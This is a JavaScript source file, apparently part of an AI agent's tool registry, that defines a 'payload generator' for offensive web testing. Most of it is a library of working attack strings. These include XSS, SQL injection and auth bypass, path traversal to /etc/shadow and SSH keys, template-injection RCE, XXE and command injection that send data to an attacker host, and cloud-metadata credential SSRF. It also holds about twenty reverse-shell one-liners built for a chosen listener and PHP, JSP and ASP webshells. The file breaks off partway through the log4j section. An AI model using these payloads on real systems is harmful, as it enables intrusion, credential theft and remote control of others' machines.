import { defineTool } from "../registry.js";
import { encodings } from "../lib/web.js";

function xss(ctx) {
  const base = [
    { name: "basic_script", payload: "<script>alert(document.domain)</script>" },
    { name: "img_onerror", payload: "<img src=x onerror=alert(document.domain)>" },
    { name: "svg_onload", payload: "<svg onload=alert(document.domain)>" },
    { name: "body_onload", payload: "<body onload=alert(document.domain)>" },
    { name: "details_ontoggle", payload: "<details open ontoggle=alert(document.domain)>" },
    { name: "iframe_srcdoc", payload: "<iframe srcdoc=\"<script>alert(1)</script>\">" },
    { name: "input_autofocus", payload: "<input autofocus onfocus=alert(document.domain)>" },
    { name: "video_onerror", payload: "<video><source onerror=alert(1)>" },
    { name: "marker_probe", payload: "<nyxXSS>" },
  ];
  if (ctx === "attr" || ctx === "attribute") return [
    { name: "dq_break", payload: "\"><script>alert(document.domain)</script>" },
    { name: "sq_break", payload: "'><script>alert(document.domain)</script>" },
    { name: "dq_event", payload: "\" autofocus onfocus=alert(document.domain) x=\"" },
    { name: "sq_event", payload: "' autofocus onfocus=alert(document.domain) x='" },
    { name: "dq_js_uri_href", payload: "\" onmouseover=\"location='javascript:alert(1)'" },
    { name: "no_angle", payload: "\" autofocus onfocus=alert(1) x=\"" },
    { name: "marker_attr", payload: "\"><nyxXSS>" },
  ];
  if (ctx === "js" || ctx === "script") return [
    { name: "js_string_break_sq", payload: "';alert(document.domain);//" },
    { name: "js_string_break_dq", payload: "\";alert(document.domain);//" },
    { name: "js_backtick", payload: "`;alert(document.domain);//" },
    { name: "js_template_expr", payload: "${alert(document.domain)}" },
    { name: "js_script_close", payload: "</script><script>alert(document.domain)</script>" },
    { name: "js_line_sep", payload: "\u2028alert(document.domain)//" },
    { name: "js_escape_slash", payload: "\\';alert(document.domain);//" },
  ];
  if (ctx === "url" || ctx === "href") return [
    { name: "javascript_uri", payload: "javascript:alert(document.domain)" },
    { name: "javascript_mixed_case", payload: "JaVaScRiPt:alert(document.domain)" },
    { name: "javascript_entity", payload: "javascript&#58;alert(document.domain)" },
    { name: "javascript_tab", payload: "java\tscript:alert(document.domain)" },
    { name: "data_html", payload: "data:text/html,<script>alert(document.domain)</script>" },
    { name: "data_base64", payload: "data:text/html;base64,PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+" },
    { name: "vbscript", payload: "vbscript:msgbox(1)" },
  ];
  return base;
}

function sqli(variant) {
  const error = [
    { name: "single_quote", payload: "'", dbms: "all" },
    { name: "double_quote", payload: "\"", dbms: "all" },
    { name: "backslash", payload: "\\", dbms: "MySQL" },
    { name: "paren_quote", payload: "')", dbms: "all" },
    { name: "int_quote", payload: "1'", dbms: "all" },
    { name: "mysql_extractvalue", payload: "1' AND extractvalue(1,concat(0x7e,version()))-- -", dbms: "MySQL" },
    { name: "mysql_updatexml", payload: "1' AND updatexml(1,concat(0x7e,(SELECT database())),1)-- -", dbms: "MySQL" },
    { name: "mysql_cast", payload: "1' AND (SELECT 1 FROM (SELECT COUNT(*),concat(version(),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -", dbms: "MySQL" },
    { name: "mssql_convert", payload: "1' AND 1=CONVERT(int,@@version)-- -", dbms: "MSSQL" },
    { name: "mssql_convert2", payload: "1' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))-- -", dbms: "MSSQL" },
    { name: "postgres_cast", payload: "1' AND 1=CAST((SELECT version()) AS int)-- -", dbms: "PostgreSQL" },
    { name: "postgres_cast2", payload: "1' AND 1=CAST((SELECT current_database()) AS int)-- -", dbms: "PostgreSQL" },
    { name: "oracle_ctxsys", payload: "1' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1))-- -", dbms: "Oracle" },
    { name: "sqlite_cast", payload: "1' AND 1=CAST((SELECT sqlite_version()) AS int)-- -", dbms: "SQLite" },
  ];
  if (variant === "boolean" || !variant) return [
    { name: "or_true_comment", payload: "' OR '1'='1'-- -" },
    { name: "or_true_hash", payload: "' OR '1'='1'#" },
    { name: "and_true", payload: "' AND '1'='1" },
    { name: "and_false", payload: "' AND '1'='2" },
    { name: "and_true_v2", payload: "1 AND 1=1" },
    { name: "and_false_v2", payload: "1 AND 1=2" },
    { name: "double_quote_boolean", payload: "\" AND \"1\"=\"1" },
    { name: "double_quote_false", payload: "\" AND \"1\"=\"2" },
    { name: "json_boolean", payload: "' OR JSON_EXTRACT('{\"a\":1}','$.a')=1-- -" },
  ].concat(error).slice(0, 14);
  if (variant === "time") return [
    { name: "mysql_sleep", payload: "1' AND SLEEP(5)-- -", dbms: "MySQL" },
    { name: "mysql_sleep_or", payload: "1' OR SLEEP(5)#", dbms: "MySQL" },
    { name: "mysql_benchmark", payload: "1' AND BENCHMARK(5000000,MD5(1))-- -", dbms: "MySQL" },
    { name: "postgres_pg_sleep", payload: "1'; SELECT pg_sleep(5)-- -", dbms: "PostgreSQL" },
    { name: "postgres_pg_sleep2", payload: "1' AND 1=(SELECT 1 FROM pg_sleep(5))-- -", dbms: "PostgreSQL" },
    { name: "mssql_waitfor", payload: "1'; WAITFOR DELAY '0:0:5'-- -", dbms: "MSSQL" },
    { name: "mssql_waitfor2", payload: "1' WAITFOR DELAY '0:0:5'-- -", dbms: "MSSQL" },
    { name: "oracle_dbms_pipe", payload: "1' AND 1=(SELECT COUNT(*) FROM ALL_USERS, (SELECT DBMS_PIPE.RECEIVE_MESSAGE('a',5) FROM DUAL))-- -", dbms: "Oracle" },
    { name: "sqlite_randomblob", payload: "1' AND 1=randomblob(500000000)-- -", dbms: "SQLite" },
  ];
  if (variant === "union") return [
    { name: "union_columns_1", payload: "' UNION SELECT NULL-- -" },
    { name: "union_columns_2", payload: "' UNION SELECT NULL,NULL-- -" },
    { name: "union_columns_3", payload: "' UNION SELECT NULL,NULL,NULL-- -" },
    { name: "union_columns_4", payload: "' UNION SELECT NULL,NULL,NULL,NULL-- -" },
    { name: "union_columns_5", payload: "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -" },
    { name: "union_version", payload: "' UNION SELECT version(),NULL,NULL-- -" },
    { name: "union_db_user", payload: "' UNION SELECT database(),user(),NULL-- -" },
    { name: "union_tables", payload: "' UNION SELECT table_name,NULL FROM information_schema.tables-- -" },
    { name: "union_columns_mysql", payload: "' UNION SELECT table_name,column_name FROM information_schema.columns WHERE table_schema=database()-- -" },
  ];
  if (variant === "auth_bypass") return [
    { name: "classic_admin", payload: "admin'-- -" },
    { name: "classic_admin_hash", payload: "admin'#" },
    { name: "classic_nospace", payload: "admin'/**/OR/**/1=1-- -" },
    { name: "or_true", payload: "' OR 1=1-- -" },
    { name: "or_true_hash", payload: "' OR 1=1#" },
    { name: "or_true_paren", payload: "' OR '1'='1'-- -" },
    { name: "or_true_paren2", payload: "') OR ('1'='1'-- -" },
    { name: "or_true_dq", payload: "\" OR \"1\"=\"1\"-- -" },
    { name: "or_true_dq_hash", payload: "\" OR 1=1#" },
    { name: "admin_or", payload: "admin' OR '1'='1" },
    { name: "admin_or_hash", payload: "admin' OR 1=1#" },
    { name: "user_pass_or", payload: "' OR ''='" },
    { name: "always_true_json", payload: "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}" },
  ];
  return error;
}

function lfi(ctx) {
  const unix = [
    { name: "traversal_8", payload: "../../../../../../../../etc/passwd" },
    { name: "traversal_4", payload: "../../../../etc/passwd" },
    { name: "absolute", payload: "/etc/passwd" },
    { name: "dots_bypass", payload: "....//....//....//....//....//....//etc/passwd" },
    { name: "nested_traversal", payload: "..%252f..%252f..%252f..%252f..%252fetc%252fpasswd" },
    { name: "url_encoded", payload: "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd" },
    { name: "utf8_overlong", payload: "..%c0%af..%c0%af..%c0%af..%c0%afetc/passwd" },
    { name: "double_dot_backslash", payload: "..\\..\\..\\..\\..\\..\\etc\\passwd" },
    { name: "proc_self_environ", payload: "../../../../../../../../proc/self/environ" },
    { name: "proc_self_cmdline", payload: "/proc/self/cmdline" },
    { name: "proc_self_status", payload: "/proc/self/status" },
    { name: "etc_shadow", payload: "../../../../../../../../etc/shadow" },
    { name: "etc_hosts", payload: "../../../../../../../../etc/hosts" },
    { name: "ssh_authorized_keys", payload: "../../../../../../../../root/.ssh/authorized_keys" },
    { name: "php_filter_passwd", payload: "php://filter/convert.base64-encode/resource=/etc/passwd" },
    { name: "php_filter_index", payload: "php://filter/convert.base64-encode/resource=index.php" },
    { name: "php_input", payload: "php://input" },
    { name: "php_data", payload: "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+" },
    { name: "php_expect", payload: "expect://id" },
    { name: "log_poison", payload: "/var/log/apache2/access.log" },
    { name: "nginx_log", payload: "/var/log/nginx/access.log" },
    { name: "auth_log", payload: "/var/log/auth.log" },
    { name: "environ_null", payload: "/proc/self/environ%00" },
  ];
  const win = [
    { name: "win_winini_bs", payload: "..\\..\\..\\..\\..\\..\\windows\\win.ini" },
    { name: "win_winini_fs", payload: "../../../../../../windows/win.ini" },
    { name: "win_system32", payload: "C:\\Windows\\System32\\drivers\\etc\\hosts" },
    { name: "win_bootini", payload: "..\\..\\..\\..\\boot.ini" },
    { name: "win_iis_log", payload: "C:\\inetpub\\logs\\LogFiles\\W3SVC1\\u_ex*.log" },
  ];
  if (ctx === "windows" || ctx === "win") return [...win, ...unix.slice(0, 8)];
  if (ctx === "unix") return unix;
  return [...unix, ...win];
}

function ssti() {
  return [
    { name: "detect_generic", engine: "multiple", payload: "{{7*7}}" },
    { name: "detect_dollar", engine: "Freemarker/SpEL/Thymeleaf", payload: "${7*7}" },
    { name: "detect_erb", engine: "ERB/EJS", payload: "<%= 7*7 %>" },
    { name: "detect_hash", engine: "SpEL/JSF", payload: "#{7*7}" },
    { name: "detect_smarty", engine: "Smarty", payload: "{7*7}" },
    { name: "detect_razor", engine: "Razor", payload: "@(7*7)" },
    { name: "jinja2_rce", engine: "Jinja2", payload: "{{ cycler.__init__.__globals__.os.popen('id').read() }}" },
    { name: "jinja2_rce2", engine: "Jinja2", payload: "{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}" },
    { name: "jinja2_rce3", engine: "Jinja2", payload: "{{ lipsum.__globals__['os'].popen('id').read() }}" },
    { name: "jinja2_rce4", engine: "Jinja2", payload: "{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}" },
    { name: "jinja2_rce_attr", engine: "Jinja2", payload: "{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}" },
    { name: "jinja2_no_underscore", engine: "Jinja2 (WAF bypass)", payload: "{{ ([]|attr('\\x5f\\x5fclass\\x5f\\x5f')) }}" },
    { name: "twig_rce", engine: "Twig", payload: "{{ ['id']|map('system')|join }}" },
    { name: "twig_rce2", engine: "Twig", payload: "{{ ['id']|filter('system')|join }}" },
    { name: "twig_rce3", engine: "Twig <1.19.1", payload: "{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}" },
    { name: "freemarker_rce", engine: "Freemarker", payload: "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}" },
    { name: "freemarker_rce2", engine: "Freemarker", payload: "${ex?new()(\"id\")}" },
    { name: "velocity_rce", engine: "Velocity", payload: "#set($x='') #set($rt=$x.class.forName('java.lang.Runtime')) #set($chr=$x.class.forName('java.lang.Character')) #set($str=$x.class.forName('java.lang.String')) #set($ex=$rt.getRuntime().exec('id')) $ex.waitFor() #set($out=$ex.getInputStream()) #foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end" },
    { name: "smarty_rce", engine: "Smarty", payload: "{system('id')}" },
    { name: "smarty_rce2", engine: "Smarty", payload: "{php}system('id');{/php}" },
    { name: "erb_rce", engine: "Ruby ERB", payload: "<%= system('id') %>" },
    { name: "ejs_rce", engine: "EJS", payload: "<%= global.process.mainModule.require('child_process').execSync('id') %>" },
    { name: "handlebars_rce", engine: "Handlebars", payload: "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub \"constructor\")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push \"return require('child_process').execSync('id');\"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}" },
    { name: "mako_rce", engine: "Mako", payload: "${__import__('os').popen('id').read()}" },
    { name: "spel_rce", engine: "Spring EL", payload: "${T(java.lang.Runtime).getRuntime().exec('id')}" },
    { name: "ognl_rce", engine: "OGNL (Struts2)", payload: "%{(#rt=@java.lang.Runtime@getRuntime().exec('id')).(#rt)}" },
    { name: "thymeleaf_rce", engine: "Thymeleaf", payload: "__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x" },
    { name: "razor_rce", engine: "Razor", payload: "@System.Diagnostics.Process.Start(\"/bin/sh\",\"-c id\")" },
    { name: "el_rce", engine: "JSP EL", payload: "${pageContext.request.getSession().setAttribute(\"a\",\"\")}" },
  ];
}

function reverseShells(lhost, lport) {
  const h = lhost || "10.0.0.1";
  const p = String(lport || 4444);
  return [
    { name: "bash_tcp", os: "linux", payload: `bash -i >& /dev/tcp/${h}/${p} 0>&1` },
    { name: "bash_tcp_196", os: "linux", payload: `0<&196;exec 196<>/dev/tcp/${h}/${p}; sh <&196 >&196 2>&196` },
    { name: "bash_udp", os: "linux", payload: `sh -i >& /dev/udp/${h}/${p} 0>&1` },
    { name: "nc_fifo", os: "linux", payload: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${h} ${p} >/tmp/f` },
    { name: "nc_e", os: "linux", payload: `nc -e /bin/sh ${h} ${p}` },
    { name: "nc_openbsd", os: "linux", payload: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -v ${h} ${p} >/tmp/f` },
    { name: "socat", os: "linux", payload: `socat TCP:${h}:${p} EXEC:'/bin/sh',pty,stderr,setsid,sigint,sane` },
    { name: "python3", os: "linux", payload: `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${h}",${p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'` },
    { name: "python_pty", os: "linux", payload: `python3 -c 'import pty,os,socket;s=socket.socket();s.connect(("${h}",${p}));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'` },
    { name: "perl", os: "linux", payload: `perl -e 'use Socket;$i="${h}";$p=${p};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'` },
    { name: "php", os: "linux", payload: `php -r '$sock=fsockopen("${h}",${p});exec("/bin/sh -i <&3 >&3 2>&3");'` },
    { name: "php_pcntl", os: "linux", payload: `php -r '$sock=fsockopen("${h}",${p});$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'` },
    { name: "ruby", os: "linux", payload: `ruby -rsocket -e'f=TCPSocket.open("${h}",${p}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'` },
    { name: "node", os: "linux", payload: `node -e "(function(){var net=require('net'),cp=require('child_process'),sh=cp.spawn('/bin/sh',[]);var c=net.connect(${p},'${h}',function(){c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);});})();"` },
    { name: "lua", os: "linux", payload: `lua5.1 -e 'local host, port = "${h}", ${p} local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, "r") local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'` },
    { name: "awk", os: "linux", payload: `awk 'BEGIN {s = "/inet/tcp/0/${h}/${p}"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null` },
    { name: "openssl", os: "linux", payload: `mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect ${h}:${p} > /tmp/s; rm /tmp/s` },
    { name: "powershell_tcp", os: "windows", payload: `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('${h}',${p});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"` },
    { name: "powershell_b64_stager", os: "windows", payload: `powershell -e <base64 of reverse shell one-liner: [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://${h}:${p}/s.ps1')"))>` },
    { name: "cmd_nishang", os: "windows", payload: `powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://${h}:${p}/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress ${h} -Port ${p}"` },
  ];
}

function webshells() {
  return [
    { name: "php_system", payload: "<?php system($_GET['c']); ?>" },
    { name: "php_eval", payload: "<?php eval($_POST['c']); ?>" },
    { name: "php_passthru", payload: "<?php passthru($_REQUEST['cmd']); ?>" },
    { name: "php_preg_replace_e", payload: "<?php preg_replace('/.*/e', $_POST['c'], ''); ?>" },
    { name: "php_assert", payload: "<?php assert($_REQUEST['c']); ?>" },
    { name: "php_short", payload: "<?=`$_GET[c]`?>" },
    { name: "jsp_cmd", payload: "<% if (request.getParameter(\"cmd\") != null) { Process p = Runtime.getRuntime().exec(request.getParameter(\"cmd\")); java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream())); String l; while ((l = br.readLine()) != null) out.println(l); } %>" },
    { name: "jsp_scriptlet", payload: "<%@ page import=\"java.util.*,java.io.*\" %><% Process p = Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>" },
    { name: "asp_cmd", payload: "<% Set o = CreateObject(\"WScript.Shell\").Exec(Request.QueryString(\"cmd\")) : Response.Write o.StdOut.ReadAll() %>" },
    { name: "aspx_cmd", payload: "<%@ Page Language=\"C#\" %><% System.Diagnostics.Process.Start(\"cmd.exe\", \"/c \" + Request[\"cmd\"]); %>" },
    { name: "node_express", payload: "app.get('/x', (req, res) => require('child_process').exec(req.query.c, (e, o) => res.send(o)));" },
  ];
}

defineTool({
  id: "payload_generator",
  label: "Payload generator",
  group: "payloads",
  brief: "Generate XSS, SQLi, LFI, XXE, SSTI, command injection, SSRF, LDAP/XPath, open redirect, CRLF, NoSQL and reverse-shell/webshell payloads with optional encoding.",
  description:
    "Context-aware offensive payload library. Types: xss (contexts: html, attr, js, url), sqli (variants: error, boolean, time, union, auth_bypass), lfi (unix, windows, php wrappers, log poisoning), xxe (file read, SSRF, php filter, parameter entity), command_injection (unix/windows, blind time), ssti (27 engine-specific detection and RCE payloads), ssrf (cloud metadata, file/gopher/dict), open_redirect, crlf, nosql, ldap, xpath, log4j, deserialization notes, reverse_shell (21 Linux/Windows one-liners for lhost:lport), webshell (PHP/JSP/ASP/ASPX/Node). Optional encoding list (url, double_url, html, base64, hex, unicode, null_byte) transforms every payload and returns encoded variants.",
  parameters: {
    type: "object",
    properties: {
      type: { type: "string", enum: ["xss", "sqli", "lfi", "xxe", "command_injection", "ssti", "ssrf", "open_redirect", "crlf", "nosql", "ldap", "xpath", "log4j", "reverse_shell", "webshell"], description: "Payload category" },
      context: { type: "string", description: "Context/variant: for xss (html|attr|js|url), sqli (error|boolean|time|union|auth_bypass), lfi (unix|windows), command_injection (unix|windows)" },
      lhost: { type: "string", description: "Listener IP for reverse_shell" },
      lport: { type: "integer", description: "Listener port for reverse_shell (default 4444)" },
      encoding: { type: "string", description: "Optional encodings to apply: url, double_url, html, base64, hex, unicode, null_byte (comma separated)" },
    },
    required: ["type"],
  },
  timeoutMs: 15000,
  async execute(args) {
    const type = String(args.type || "").toLowerCase();
    const ctx = args.context ? String(args.context).toLowerCase() : undefined;
    const lhost = args.lhost ? String(args.lhost) : "10.0.0.1";
    const lport = Number(args.lport) > 0 ? Math.trunc(Number(args.lport)) : 4444;
    let payloads;
    let notes;
    switch (type) {
      case "xss": payloads = xss(ctx); break;
      case "sqli": payloads = sqli(ctx); break;
      case "lfi": payloads = lfi(ctx); break;
      case "ssti": payloads = ssti(); break;
      case "xxe":
        payloads = [
          { name: "file_read_unix", payload: `<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>` },
          { name: "file_read_windows", payload: `<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>` },
          { name: "php_filter", payload: `<!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>` },
          { name: "ssrf_metadata", payload: `<!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]><root>&xxe;</root>` },
          { name: "expect_rce", payload: `<!DOCTYPE root [<!ENTITY xxe SYSTEM "expect://id">]><root>&xxe;</root>` },
          { name: "parameter_entity_oob", payload: `<!DOCTYPE root [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER/?x=%file;'>">%eval;%exfil;]>` },
          { name: "utf16_bypass", payload: `<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>` },
          { name: "xinclude", payload: `<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>` },
          { name: "svg_xxe", payload: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="file:///etc/passwd"/></svg>` },
        ];
        notes = "For blind XXE use an external DTD on a listener you control and reference it via SYSTEM \"http://LHOST/evil.dtd\".";
        break;
      case "command_injection":
        payloads = ctx === "windows" || ctx === "win"
          ? [
              { name: "win_and", payload: "& whoami" },
              { name: "win_pipe", payload: "| whoami" },
              { name: "win_and2", payload: "&& whoami" },
              { name: "win_or", payload: "|| whoami" },
              { name: "win_semicolon", payload: "; whoami" },
              { name: "win_cmd_c", payload: "cmd /c whoami" },
              { name: "win_powershell", payload: "& powershell -c whoami" },
              { name: "win_newline", payload: "%0a whoami" },
              { name: "win_time_ping", payload: "& ping -n 6 127.0.0.1 &" },
              { name: "win_time_timeout", payload: "& timeout /t 5 /nobreak &" },
              { name: "win_quoted", payload: "\" & whoami & \"" },
              { name: "win_caret_bypass", payload: "& who^ami" },
              { name: "win_dollar", payload: "& echo %USERNAME% %COMPUTERNAME%" },
              { name: "win_env", payload: "& set" },
            ]
          : [
              { name: "unix_semicolon", payload: "; id" },
              { name: "unix_pipe", payload: "| id" },
              { name: "unix_and", payload: "&& id" },
              { name: "unix_or", payload: "|| id" },
              { name: "unix_dollar", payload: "$(id)" },
              { name: "unix_backtick", payload: "`id`" },
              { name: "unix_newline", payload: "%0a id" },
              { name: "unix_squote", payload: "'; id; #" },
              { name: "unix_dquote", payload: "\"; id; #" },
              { name: "unix_between_quotes", payload: "\"$(id)\"" },
              { name: "unix_ifs_bypass", payload: "cat${IFS}/etc/passwd" },
              { name: "unix_time_sleep", payload: "; sleep 5" },
              { name: "unix_time_ping", payload: "| ping -c 5 127.0.0.1" },
              { name: "unix_dns_oob", payload: "; nslookup $(whoami).ATTACKER.tld" },
              { name: "unix_curl_oob", payload: "; curl http://ATTACKER/?$(id|base64 -w0)" },
              { name: "unix_whoami", payload: "$(whoami)" },
              { name: "unix_uname", payload: "; uname -a" },
            ];
        break;
      case "ssrf":
        payloads = [
          { name: "aws_metadata", payload: "http://169.254.169.254/latest/meta-data/" },
          { name: "aws_iam_creds", payload: "http://169.254.169.254/latest/meta-data/iam/security-credentials/" },
          { name: "aws_userdata", payload: "http://169.254.169.254/latest/user-data" },
          { name: "aws_imdsv2_put", payload: "PUT http://169.254.169.254/latest/api/token (header X-aws-ec2-metadata-token-ttl-seconds: 21600)" },
          { name: "gcp_metadata", payload: "http://metadata.google.internal/computeMetadata/v1/ (header Metadata-Flavor: Google)" },
          { name: "azure_metadata", payload: "http://169.254.169.254/metadata/instance?api-version=2021-02-01 (header Metadata: true)" },
          { name: "digitalocean", payload: "http://169.254.169.254/metadata/v1.json" },
          { name: "alibaba", payload: "http://100.100.100.200/latest/meta-data/" },
          { name: "oracle", payload: "http://169.254.169.254/opc/v1/instance/" },
          { name: "localhost", payload: "http://127.0.0.1:80/" },
          { name: "localhost_admin", payload: "http://127.0.0.1:8080/admin" },
          { name: "ipv6_loopback", payload: "http://[::1]:80/" },
          { name: "decimal_ip", payload: "http://2130706433/" },
          { name: "octal_ip", payload: "http://0177.0.0.1/" },
          { name: "hex_ip", payload: "http://0x7f.0x0.0x0.0x1/" },
          { name: "short_ip", payload: "http://127.1/" },
          { name: "dns_rebind_style", payload: "http://localtest.me/" },
          { name: "file_passwd", payload: "file:///etc/passwd" },
          { name: "file_winini", payload: "file:///c:/windows/win.ini" },
          { name: "gopher_redis", payload: "gopher://127.0.0.1:6379/_PING%0D%0A" },
          { name: "dict_memcached", payload: "dict://127.0.0.1:11211/stats" },
        ];
        break;
      case "open_redirect":
        payloads = [
          { name: "absolute", payload: "https://evil.example/" },
          { name: "protocol_relative", payload: "//evil.example/" },
          { name: "triple_slash", payload: "///evil.example/" },
          { name: "backslash", payload: "https://evil.example\\@target.example/" },
          { name: "backslash_only", payload: "\\\\evil.example/" },
          { name: "at_confusion", payload: "https://target.example@evil.example/" },
          { name: "encoded_proto", payload: "https%3A%2F%2Fevil.example%2F" },
          { name: "double_encoded_proto", payload: "https%253A%252F%252Fevil.example%252F" },
          { name: "scheme_relative_encoded", payload: "%2F%2Fevil.example%2F" },
          { name: "leading_whitespace", payload: " https://evil.example/" },
          { name: "newline_prefix", payload: "%0d%0ahttps://evil.example/" },
          { name: "javascript_uri", payload: "javascript:alert(document.domain)" },
          { name: "data_uri", payload: "data:text/html,<script>alert(document.domain)</script>" },
          { name: "subdomain_suffix", payload: "https://target.example.evil.example/" },
          { name: "crdot", payload: "https://evil.example%2e.target.example/" },
        ];
        break;
      case "crlf":
        payloads = [
          { name: "header_inject", payload: "foo%0d%0aX-Injected: nyx" },
          { name: "cookie_inject", payload: "foo%0d%0aSet-Cookie: session=nyx; Path=/" },
          { name: "location_inject", payload: "foo%0d%0aLocation: https://evil.example/" },
          { name: "double_encode", payload: "foo%250d%250aX-Injected:%20nyx" },
          { name: "utf8_lf", payload: "foo%E5%98%8A%E5%98%8DSet-Cookie:%20nyx=1" },
          { name: "cr_only", payload: "foo%0dX-Injected:%20nyx" },
          { name: "lf_only", payload: "foo%0aX-Injected:%20nyx" },
          { name: "body_split", payload: "%0d%0a%0d%0a<html>injected</html>" },
        ];
        break;
      case "nosql":
        payloads = [
          { name: "ne_null_json", payload: "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}" },
          { name: "gt_empty_json", payload: "{\"username\":{\"$gt\":\"\"},\"password\":{\"$gt\":\"\"}}" },
          { name: "regex_json", payload: "{\"username\":{\"$regex\":\".*\"},\"password\":{\"$regex\":\".*\"}}" },
          { name: "exists_json", payload: "{\"username\":{\"$exists\":true},\"password\":{\"$exists\":true}}" },
          { name: "ne_query", payload: "username[$ne]=x&password[$ne]=x" },
          { name: "gt_query", payload: "username[$gt]=&password[$gt]=" },
          { name: "regex_query", payload: "username[$regex]=.*&password[$regex]=.*" },
          { name: "where_js", payload: "'; return true; var x='" },
          { name: "where_js_json", payload: "{\"$where\":\"return true\"}" },
          { name: "in_array", payload: "{\"username\":{\"$in\":[\"admin\",\"administrator\",\"root\"]},\"password\":{\"$ne\":\"\"}}" },
        ];
        break;
      case "ldap":
        payloads = [
          { name: "auth_bypass_star", payload: "*)(uid=*))(|(uid=*" },
          { name: "auth_bypass_null", payload: "admin)(&)" },
          { name: "auth_bypass_pass", payload: "*)(|(password=*))" },
          { name: "blind_true_false", payload: "x)(|(cn=*))" },
          { name: "wildcard_user", payload: "*" },
          { name: "dn_injection", payload: "admin,dc=example,dc=com)(|(objectClass=*" },
          { name: "extended_match", payload: "admin)(|(userPassword=*))" },
          { name: "null_byte", payload: "admin%00" },
        ];
        break;
      case "xpath":
        payloads = [
          { name: "auth_bypass_1", payload: "' or '1'='1" },
          { name: "auth_bypass_2", payload: "' or 1=1 or ''='" },
          { name: "auth_bypass_3", payload: "admin' or '1'='1" },
          { name: "auth_bypass_4", payload: "x' or name()='username' or 'x'='y" },
          { name: "double_quote", payload: "\" or \"1\"=\"1" },
          { name: "or_true", payload: "' or true() or 'a'='a" },
          { name: "substring_count", payload: "' and string-length(//user[1]/password)=8 and '1'='1" },
          { name: "extract_node", payload: "' and substring(//user[1]/password,1,1)='a' and '1'='1" },
        ];
        break;
      case "log4j":
        payloads = [
          { name: "basic", payload: "${jndi:ldap://LHOST:1389/a}" },
          { name: "dns", payload: "${jndi:dns://LHOST:53/a}" },
